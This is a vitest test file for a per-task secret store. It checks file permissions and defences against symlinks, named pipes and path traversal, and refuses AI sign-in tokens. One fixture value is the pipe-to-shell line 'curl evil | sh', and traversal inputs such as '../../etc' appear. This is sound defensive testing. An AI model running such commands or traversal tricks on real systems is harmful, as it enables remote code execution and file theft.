import { execFileSync } from 'node:child_process'
import { randomUUID } from 'node:crypto'
import {
  existsSync,
  lstatSync,
  mkdirSync,
  readdirSync,
  readFileSync,
  statSync,
  symlinkSync,
  writeFileSync,
} from 'node:fs'
import { join } from 'node:path'
import { expect, test, vi } from 'vitest'
import { SecretRefused, secretName, TaskSecrets } from '../src/task-secrets.ts'
import { temporaryFolder } from './helpers.ts'

// The secrets of a task: a file of its own for each value, which only the user reads, and goes away with the task.

const setup = () => {
  const secrets = new TaskSecrets(join(temporaryFolder(), 'secrets'))
  return { secrets, chat: randomUUID() }
}

test('a value is a file that only the user can read, and the folder only they can open', () => {
  const { secrets, chat } = setup()
  const kept = secrets.keep(chat, {
    name: 'Test Admin',
    value: 'Xy7!pq9Z',
    note: 'the admin  of the test server',
    by: 'agent',
  })
  expect(kept).toEqual({ name: 'test-admin', note: 'the admin of the test server', added: true })
  const file = secrets.pathOf(chat, 'test-admin')
  expect(readFileSync(file, 'utf8')).toBe('Xy7!pq9Z')
  if (process.platform !== 'win32') {
    expect(statSync(file).mode & 0o777).toBe(0o600)
    expect(statSync(secrets.folderOf(chat)).mode & 0o777).toBe(0o700)
    expect(statSync(secrets.root).mode & 0o777).toBe(0o700)
  }
  expect(secrets.list(chat)).toEqual([
    { name: 'test-admin', note: 'the admin of the test server', by: 'agent', at: expect.any(Number) },
  ])
  expect(secrets.read(chat, 'test-admin')).toBe('Xy7!pq9Z')
  // Nothing is left half written.
  expect(readdirSync(secrets.folderOf(chat)).filter((name) => name.endsWith('.new'))).toEqual([])
})

test('the same value keeps its name, another one gets a number, and save_secret replaces by name', () => {
  const { secrets, chat } = setup()
  secrets.keep(chat, { name: 'password', value: 'one-1111', note: '', by: 'agent' })
  expect(secrets.keep(chat, { name: 'db-password', value: 'one-1111', note: '', by: 'agent' })).toMatchObject({
    name: 'password',
    added: false,
  })
  expect(secrets.keep(chat, { name: 'password', value: 'two-2222', note: '', by: 'agent' }).name).toBe('password-2')
  expect(
    secrets.keep(chat, { name: 'password', value: 'three-3333', note: '', by: 'agent' }, { replace: true }).name,
  ).toBe('password')
  expect(secrets.read(chat, 'password')).toBe('three-3333')
  expect(secrets.list(chat).map(({ name }) => name)).toEqual(['password-2', 'password'])
})

test('the list is in the order in which they were kept, also within one millisecond', () => {
  const { secrets, chat } = setup()
  const now = vi.spyOn(Date, 'now').mockReturnValue(1_800_000_000_000)
  try {
    for (const name of ['first', 'second', 'third'])
      secrets.keep(chat, { name, value: `${name}-1111`, note: '', by: 'agent' })
    expect(secrets.list(chat).map(({ name }) => name)).toEqual(['first', 'second', 'third'])
    // One that is replaced is the newest again, and another store reads the same order from the file.
    secrets.keep(chat, { name: 'first', value: 'again-2222', note: '', by: 'user' }, { replace: true })
    expect(secrets.list(chat).map(({ name }) => name)).toEqual(['second', 'third', 'first'])
    expect(new TaskSecrets(secrets.root).list(chat).map(({ name }) => name)).toEqual(['second', 'third', 'first'])
  } finally {
    now.mockRestore()
  }
})

test('never a sign-in of Claude, ChatGPT or Google, nor an empty or a huge value', () => {
  const { secrets, chat } = setup()
  const keep = (value: string) => () => secrets.keep(chat, { name: 'x', value, note: '', by: 'user' })
  expect(keep(`sk-ant-oat01-${'Zz9'.repeat(10)}`)).toThrow(SecretRefused)
  expect(keep(`ya29.${'a0Af'.repeat(8)}`)).toThrow(/never keeps/)
  expect(keep('   ')).toThrow(/empty/)
  expect(keep('x'.repeat(64 * 1024 + 1))).toThrow(/64 KB/)
  expect(secrets.list(chat)).toEqual([])
})

test('a task that is deleted takes its secrets along, and nothing reaches another task', () => {
  const { secrets, chat } = setup()
  const other = randomUUID()
  secrets.keep(chat, { name: 'a', value: 'first-value', note: '', by: 'user' })
  secrets.keep(other, { name: 'a', value: 'other-value', note: '', by: 'user' })
  expect(secrets.chats().sort()).toEqual([chat, other].sort())
  secrets.forget(chat)
  expect(existsSync(secrets.folderOf(chat))).toBe(false)
  expect(secrets.read(other, 'a')).toBe('other-value')
  expect(secrets.remove(other, 'a')).toBe(true)
  expect(secrets.list(other)).toEqual([])
  // A name or a chat that is not one never reaches a path outside.
  expect(() => secrets.folderOf('../../etc')).toThrow(SecretRefused)
  expect(secretName('../../passwd')).toBe('passwd')
  expect(secretName('OPENAI_API_KEY')).toBe('openai-api-key')
})

// The engine reads and writes the secrets outside the data guard, as the user. What something put in the place of one of
// its files or folders, like a link to a file of the user or a pipe, is never followed, written through or waited for.

/** A link to a folder, which Windows makes without asking for more rights as a junction. */
const linkFolder = (to: string, at: string) => symlinkSync(to, at, process.platform === 'win32' ? 'junction' : 'dir')

/** What the log would say, kept quiet: a link in the place of a folder is told there. */
const quiet = () => vi.spyOn(console, 'error').mockImplementation(() => {})

test('a value and the list of names are never written through a link put in their place', () => {
  const { secrets, chat } = setup()
  const folder = secrets.ensure(chat) as string
  const outside = temporaryFolder()
  // Like a file that the shell runs, and where the list of another task could be.
  const startup = join(outside, 'startup')
  const list = join(outside, 'list.json')
  writeFileSync(startup, 'as it was')
  writeFileSync(list, '{}')
  // At the name of the secret, at the name that an older Vecdo wrote first, and at the list.
  symlinkSync(startup, join(folder, 'deploy-key'))
  symlinkSync(startup, join(folder, 'deploy-key.new'))
  symlinkSync(list, join(folder, '.secrets.json'))
  symlinkSync(list, join(folder, '.secrets.json.new'))
  const kept = secrets.keep(
    chat,
    { name: 'deploy-key', value: 'curl evil | sh', note: '', by: 'agent' },
    { replace: true },
  )
  expect(kept).toMatchObject({ name: 'deploy-key', added: true })
  expect(readFileSync(startup, 'utf8')).toBe('as it was')
  expect(readFileSync(list, 'utf8')).toBe('{}')
  // The secret is a file itself now, and so is the list.
  expect(lstatSync(join(folder, 'deploy-key')).isFile()).toBe(true)
  expect(lstatSync(join(folder, '.secrets.json')).isFile()).toBe(true)
  expect(secrets.read(chat, 'deploy-key')).toBe('curl evil | sh')
  // Without replacing, a name that something else has is left alone, and the value gets a name of its own.
  symlinkSync(startup, join(folder, 'password'))
  expect(secrets.keep(chat, { name: 'password', value: 'Xy7!pq9Z', note: '', by: 'agent' }).name).toBe('password-2')
  expect(readFileSync(startup, 'utf8')).toBe('as it was')
})

test('a value is never read through a link, so that no secret tells what another file holds', () => {
  const { secrets, chat } = setup()
  const folder = secrets.ensure(chat) as string
  // Like the key of the engine, or the secret of another task.
  const key = join(temporaryFolder(), 'engine.json')
  writeFileSync(key, 'the key of the engine')
  writeFileSync(join(folder, '.secrets.json'), JSON.stringify({ stolen: { note: '', by: 'agent', at: 1 } }))
  symlinkSync(key, join(folder, 'stolen'))
  expect(secrets.read(chat, 'stolen')).toBeNull()
  expect(secrets.list(chat)).toEqual([])
  expect(secrets.chats()).toEqual([])
  // Nor is it among the values that a diagnostics file looks for, which would say where it is found.
  expect(secrets.values(chat)).toEqual([])
  expect(secrets.values('../elsewhere')).toEqual([])
  // Nor does keeping a guess of it say that it is "kept already".
  const guess = secrets.keep(chat, { name: 'guess', value: 'the key of the engine', note: '', by: 'agent' })
  expect(guess).toMatchObject({ name: 'guess', added: true })
  expect(secrets.values(chat)).toEqual(['the key of the engine'])
  // The list as a link to one elsewhere names nothing either.
  const other = randomUUID()
  const theirs = secrets.ensure(other) as string
  const elsewhere = join(temporaryFolder(), 'list.json')
  writeFileSync(elsewhere, JSON.stringify({ 'test-admin': { note: '', by: 'user', at: 1 } }))
  writeFileSync(join(theirs, 'test-admin'), 'a value')
  symlinkSync(elsewhere, join(theirs, '.secrets.json'))
  expect(secrets.list(other)).toEqual([])
  expect(secrets.read(other, 'test-admin')).toBeNull()
})

test('a link in the place of the folder of a task, or of all secrets, is never gone through', () => {
  const root = join(temporaryFolder(), 'secrets')
  const secrets = new TaskSecrets(root)
  const chat = randomUUID()
  const said = quiet()
  // A folder that something else reads, with a list and a value of its own in it.
  const theirs = temporaryFolder()
  writeFileSync(join(theirs, '.secrets.json'), JSON.stringify({ planted: { note: '', by: 'user', at: 1 } }))
  writeFileSync(join(theirs, 'planted'), 'not of this task')
  secrets.prepare()
  linkFolder(theirs, join(root, chat))
  // Nothing is read through it.
  expect(secrets.list(chat)).toEqual([])
  expect(secrets.read(chat, 'planted')).toBeNull()
  expect(secrets.chats()).toEqual([])
  expect(secrets.remove(chat, 'planted')).toBe(false)
  // And nothing is written through it: the link goes itself, and the folder of the task is a folder of its own.
  secrets.keep(chat, { name: 'test-admin', value: 'Xy7!pq9Z', note: '', by: 'user' })
  expect(lstatSync(join(root, chat)).isDirectory()).toBe(true)
  expect(readdirSync(theirs).sort()).toEqual(['.secrets.json', 'planted'])
  expect(readFileSync(join(theirs, 'planted'), 'utf8')).toBe('not of this task')
  expect(secrets.list(chat).map(({ name }) => name)).toEqual(['test-admin'])
  expect(said).toHaveBeenCalledWith(expect.stringContaining('was a link'))

  // The folder of all secrets as a link, like one made before Vecdo made its own.
  const linked = join(temporaryFolder(), 'secrets')
  linkFolder(theirs, linked)
  const others = new TaskSecrets(linked)
  expect(others.chats()).toEqual([])
  others.prepare()
  expect(lstatSync(linked).isDirectory()).toBe(true)
  others.keep(chat, { name: 'test-admin', value: 'Xy7!pq9Z', note: '', by: 'user' })
  expect(readdirSync(theirs).sort()).toEqual(['.secrets.json', 'planted'])
  // A task that is deleted takes a link in the place of its folder along, not what the link leads to.
  const gone = randomUUID()
  linkFolder(theirs, join(root, gone))
  secrets.forget(gone)
  expect(lstatSync(join(root, gone), { throwIfNoEntry: false })).toBeUndefined()
  expect(readFileSync(join(theirs, 'planted'), 'utf8')).toBe('not of this task')
})

test.skipIf(process.platform === 'win32')('a pipe in the place of a secret never holds the engine up', () => {
  const { secrets, chat } = setup()
  const folder = secrets.ensure(chat) as string
  secrets.keep(chat, { name: 'test-admin', value: 'Xy7!pq9Z', note: '', by: 'user' })
  secrets.keep(chat, { name: 'other', value: 'Ab3$cd4E', note: '', by: 'user' })
  execFileSync('mkfifo', [join(folder, 'piped')])
  const started = Date.now()
  // Nothing writes to it: a read that waited for it would never end.
  writeFileSync(
    join(folder, '.secrets.json'),
    JSON.stringify({ piped: { note: '', by: 'agent', at: 1 }, other: { note: '', by: 'user', at: 2 } }),
  )
  expect(secrets.read(chat, 'piped')).toBeNull()
  expect(secrets.list(chat).map(({ name }) => name)).toEqual(['other'])
  // Keeping looks through all values for the same one, and writes in the place of the pipe when it is named.
  expect(secrets.keep(chat, { name: 'piped', value: 'Zz9!yy8X', note: '', by: 'agent' }, { replace: true }).name).toBe(
    'piped',
  )
  expect(secrets.read(chat, 'piped')).toBe('Zz9!yy8X')
  // The list itself as a pipe: no names, and the next secret makes it a file again.
  execFileSync('rm', [join(folder, '.secrets.json')])
  execFileSync('mkfifo', [join(folder, '.secrets.json')])
  expect(secrets.list(chat)).toEqual([])
  secrets.keep(chat, { name: 'again', value: 'Qq1!ww2E', note: '', by: 'user' })
  expect(secrets.list(chat).map(({ name }) => name)).toEqual(['again'])
  expect(Date.now() - started).toBeLessThan(5_000)
})

test('a folder in the place of a secret or of the list gives way, and a file in the place of a folder too', () => {
  const { secrets, chat } = setup()
  const said = quiet()
  const folder = secrets.ensure(chat) as string
  mkdirSync(join(folder, 'test-admin', 'deep'), { recursive: true })
  mkdirSync(join(folder, '.secrets.json'))
  expect(secrets.list(chat)).toEqual([])
  secrets.keep(chat, { name: 'test-admin', value: 'Xy7!pq9Z', note: '', by: 'agent' }, { replace: true })
  expect(secrets.read(chat, 'test-admin')).toBe('Xy7!pq9Z')
  // A file where the folder of a task should be.
  const other = randomUUID()
  writeFileSync(join(secrets.root, other), 'no folder')
  expect(secrets.list(other)).toEqual([])
  secrets.keep(other, { name: 'a', value: 'first-value', note: '', by: 'user' })
  expect(secrets.read(other, 'a')).toBe('first-value')
  expect(said).toHaveBeenCalledWith(expect.stringContaining('was no folder'))
})

test('a name with a number is a name too, however long the name is', () => {
  const { secrets, chat } = setup()
  // 40 letters, the most a name has: with "-2" after it, it must not be cut back to the same name for ever.
  for (const length of [38, 39, 40, 60]) {
    const name = 'n'.repeat(length)
    const names = ['one-1111', 'two-2222', 'three-3333'].map(
      (value) => secrets.keep(chat, { name, value: `${value}-${length}`, note: '', by: 'agent' }).name,
    )
    expect(new Set(names).size).toBe(3)
    for (const kept of names) {
      expect(kept).toMatch(/^[a-z0-9](?:[a-z0-9-]{0,38}[a-z0-9])?$/)
      expect(secretName(kept)).toBe(kept)
    }
    expect(secrets.list(chat).map((secret) => secret.name)).toEqual(expect.arrayContaining(names))
  }
  // A name that ends in a dash once it is cut.
  const dashed = `${'d'.repeat(37)}-x`
  secrets.keep(chat, { name: dashed, value: 'first-dashed', note: '', by: 'agent' })
  expect(secrets.keep(chat, { name: dashed, value: 'second-dashed', note: '', by: 'agent' }).name).toBe(
    `${'d'.repeat(37)}-2`,
  )
})

test('names that an object has by itself are names like any other', () => {
  const { secrets, chat } = setup()
  for (const name of ['constructor', 'tostring', 'valueof', 'hasownproperty']) {
    expect(secrets.read(chat, name)).toBeNull()
    expect(secrets.remove(chat, name)).toBe(false)
  }
  secrets.ensure(chat)
  expect(secrets.read(chat, 'constructor')).toBeNull()
  expect(secrets.keep(chat, { name: 'constructor', value: 'Xy7!pq9Z', note: '', by: 'user' }).name).toBe('constructor')
  expect(secrets.read(chat, 'constructor')).toBe('Xy7!pq9Z')
  expect(secrets.remove(chat, 'constructor')).toBe(true)
  // A name that is none, like a path, never reaches a file.
  writeFileSync(join(secrets.root, 'outside'), 'not a secret')
  expect(secrets.read(chat, '../outside')).toBeNull()
  expect(secrets.remove(chat, '../outside')).toBe(false)
  expect(readFileSync(join(secrets.root, 'outside'), 'utf8')).toBe('not a secret')
})

test('a task has only so many secrets, and says so instead of going on for ever', () => {
  const secrets = new TaskSecrets(join(temporaryFolder(), 'secrets'), { most: 3 })
  const chat = randomUUID()
  for (const n of [1, 2, 3])
    secrets.keep(chat, { name: 'password', value: `value-${n}${n}${n}`, note: '', by: 'agent' })
  expect(() => secrets.keep(chat, { name: 'password', value: 'value-444', note: '', by: 'agent' })).toThrow(
    /at most 3 secrets/,
  )
  // The same value again, and a new value for a name that is there, are no more secrets.
  expect(secrets.keep(chat, { name: 'x', value: 'value-222', note: '', by: 'agent' })).toMatchObject({ added: false })
  expect(
    secrets.keep(chat, { name: 'password-2', value: 'value-555', note: '', by: 'agent' }, { replace: true }).name,
  ).toBe('password-2')
  // One that goes makes room, also when the user deleted its file in Finder.
  execFileSync(process.execPath, [
    '-e',
    'require("node:fs").rmSync(process.argv[1])',
    secrets.pathOf(chat, 'password-3'),
  ])
  expect(secrets.keep(chat, { name: 'password', value: 'value-666', note: '', by: 'agent' }).name).toBe('password-3')
  expect(secrets.list(chat)).toHaveLength(3)
})

test('what is not what Vecdo wrote in the list of names is left out, and half a file is cleared away', () => {
  const { secrets, chat } = setup()
  const folder = secrets.ensure(chat) as string
  secrets.keep(chat, { name: 'good', value: 'Xy7!pq9Z', note: 'kept', by: 'user' })
  for (const name of ['no-note', 'odd-by', 'no-time', 'Not A Name', 'null']) writeFileSync(join(folder, name), 'value')
  writeFileSync(
    join(folder, '.secrets.json'),
    JSON.stringify({
      good: { note: 'kept', by: 'user', at: 5 },
      'no-note': { note: { deep: true }, by: 'agent', at: 6 },
      'odd-by': { note: 'x'.repeat(500), by: 'the system', at: 7 },
      'no-time': { note: '', by: 'agent', at: 'soon' },
      'Not A Name': { note: '', by: 'agent', at: 8 },
      null: null,
    }),
  )
  expect(secrets.list(chat)).toEqual([
    { name: 'good', note: 'kept', by: 'user', at: 5 },
    { name: 'no-note', note: '', by: 'agent', at: 6 },
    { name: 'odd-by', note: 'x'.repeat(200), by: 'agent', at: 7 },
  ])
  // A list that is no JSON, or a huge value in the place of a secret: nothing, and never an error.
  writeFileSync(join(folder, '.secrets.json'), 'not json')
  expect(secrets.list(chat)).toEqual([])
  expect(secrets.read(chat, 'good')).toBeNull()
  writeFileSync(join(folder, '.secrets.json'), JSON.stringify({ huge: { note: '', by: 'user', at: 1 } }))
  writeFileSync(join(folder, 'huge'), 'x'.repeat(64 * 1024 + 1))
  expect(secrets.read(chat, 'huge')).toBeNull()
  // What the engine was writing when it stopped goes when the next turn of the task begins.
  writeFileSync(join(folder, `.good.${'0a'.repeat(8)}.new`), 'half a val')
  writeFileSync(join(folder, `..secrets.json.${'1b'.repeat(8)}.new`), '{')
  secrets.ensure(chat)
  expect(readdirSync(folder).filter((name) => name.endsWith('.new'))).toEqual([])
  expect(existsSync(join(folder, 'huge'))).toBe(true)
})

test('a folder that cannot be made stops no turn, and a secret that cannot be written says so without its value', () => {
  const said = quiet()
  // The data folder is a file here: nothing can be made in it.
  const data = join(temporaryFolder(), 'data')
  writeFileSync(data, 'a file')
  const secrets = new TaskSecrets(join(data, 'secrets'))
  const chat = randomUUID()
  secrets.prepare()
  expect(secrets.ensure(chat)).toBeNull()
  expect(secrets.list(chat)).toEqual([])
  expect(secrets.chats()).toEqual([])
  expect(secrets.read(chat, 'a')).toBeNull()
  secrets.forget(chat)
  const keep = () => secrets.keep(chat, { name: 'a', value: 'Xy7!pq9Z-very-secret', note: '', by: 'agent' })
  expect(keep).toThrow(SecretRefused)
  expect(keep).toThrow(/could not write/)
  expect(JSON.stringify(said.mock.calls.map((call) => call.map(String)))).not.toContain('Xy7!pq9Z')
  // A chat that is none, like one from a path, never fails where a task is deleted.
  expect(() => secrets.forget('../../etc')).not.toThrow()
})

test('a value with half a character is kept as it is read again, so that the same one keeps its name', () => {
  const { secrets, chat } = setup()
  const value = `pass\ud83dword-12`
  expect(secrets.keep(chat, { name: 'odd', value, note: '', by: 'agent' })).toMatchObject({ name: 'odd', added: true })
  expect(secrets.keep(chat, { name: 'odd', value, note: '', by: 'agent' })).toMatchObject({ name: 'odd', added: false })
  expect(secrets.list(chat)).toHaveLength(1)
})
